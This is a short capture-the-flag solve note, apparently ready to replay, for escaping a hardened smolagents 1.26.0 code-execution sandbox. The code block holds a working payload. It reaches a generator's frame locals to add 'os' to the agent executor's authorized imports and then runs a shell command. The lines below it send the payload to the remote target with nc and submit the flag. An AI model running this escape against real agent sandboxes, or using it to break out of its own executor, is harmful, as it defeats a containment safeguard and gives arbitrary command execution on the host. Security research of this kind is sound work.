# smolagents-current — smolagents 1.26.0 hardened pyjail (SOLVED LOCALLY — replay and submit)
Win: `/readflag`. VERIFIED payload (`challenges/smolagents-current/esc5.py`), public CVE-2026-4963:
```
class Evil:
    def __str__(self):
        g = (x for x in [1])
        g.gi_frame.f_locals["authorized_imports"].append("os")
        return "x"

str(Evil())
import os
os.system("/readflag")
```
Local: `./scripts/runlocal.sh smolagents-current 17865`. Remote:
`./scripts/withinst.py smolagents-current -- bash -c 'base64 -w0 challenges/smolagents-current/esc5.py | nc -q 8 $HOST $PORT'`
Submit: `python3 scripts/ycc.py submit smolagents-current 'flag{...}'`
